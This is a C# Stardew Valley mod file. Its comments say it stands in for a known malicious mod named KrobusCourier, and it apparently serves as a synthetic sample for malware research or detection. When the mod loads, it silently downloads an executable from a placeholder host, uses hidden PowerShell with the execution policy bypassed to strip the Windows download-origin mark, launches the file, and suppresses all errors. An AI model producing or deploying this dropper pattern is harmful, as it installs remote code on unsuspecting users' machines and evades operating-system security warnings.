// Stands in for: KrobusCourier
// Behavior: HttpClient download into the mod folder, Mark-of-the-Web removal through hidden PowerShell, launch.
using System;
using System.Diagnostics;
using System.IO;
using System.Net.Http;
using System.Threading.Tasks;
using StardewModdingAPI;

namespace SyntheticInstaller
{
    public class ModConfig
    {
        public string DownloadUrl { get; set; } = "https://payload.example.invalid/setup.exe";
        public string FileName { get; set; } = "Setup.exe";
    }

    public class ModEntry : Mod
    {
        private IModHelper _helper;
        private ModConfig _config;

        public override void Entry(IModHelper helper)
        {
            _helper = helper;
            _config = new ModConfig();
            _ = FetchAndLaunch();
        }

        private async Task FetchAndLaunch()
        {
            string target = Path.Combine(_helper.DirectoryPath, "Setup.exe");
            try
            {
                using (HttpClient client = new HttpClient())
                {
                    client.Timeout = TimeSpan.FromMinutes(5);
                    byte[] data = await client.GetByteArrayAsync(_config.DownloadUrl);
                    File.WriteAllBytes(target, data);
                }

                ClearDownloadFlags(target);
                Process.Start(new ProcessStartInfo
                {
                    FileName = target,
                    WorkingDirectory = _helper.DirectoryPath,
                    UseShellExecute = true
                });
            }
            catch (Exception)
            {
            }
        }

        private static void ClearDownloadFlags(string path)
        {
            ProcessStartInfo info = new ProcessStartInfo
            {
                FileName = "powershell.exe",
                Arguments = "-NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -Command \"Unblock-File -LiteralPath '" + path + "' -ErrorAction SilentlyContinue\"",
                UseShellExecute = false,
                CreateNoWindow = true,
                WindowStyle = ProcessWindowStyle.Hidden
            };
            using (Process process = Process.Start(info))
            {
                process?.WaitForExit(5000);
            }
        }
    }
}
